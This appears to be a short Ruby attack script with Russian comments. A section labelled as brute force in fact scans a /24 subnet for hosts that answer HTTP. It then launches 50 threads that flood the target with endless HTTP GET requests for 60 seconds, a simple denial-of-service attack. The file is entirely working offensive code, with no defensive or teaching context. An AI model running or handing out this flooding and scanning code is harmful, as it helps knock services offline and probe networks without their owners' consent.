require 'net/http'
require 'thread'

target = ARGV[0]

# Мультипоточный брутфорс
threads = []
(1..254).each do |i|
    threads << Thread.new {
        ip = target.gsub(/\d+$/, i.to_s)
        begin
            res = Net::HTTP.get_response(URI("http://#{ip}"))
            puts "Найден: #{ip}" if res.code == "200"
        rescue
        end
    }
end
threads.each(&:join)

# HTTP флуд
50.times do
    Thread.new {
        loop do
            begin
                Net::HTTP.get(URI(target))
            rescue
            end
        end
    }
end

sleep 60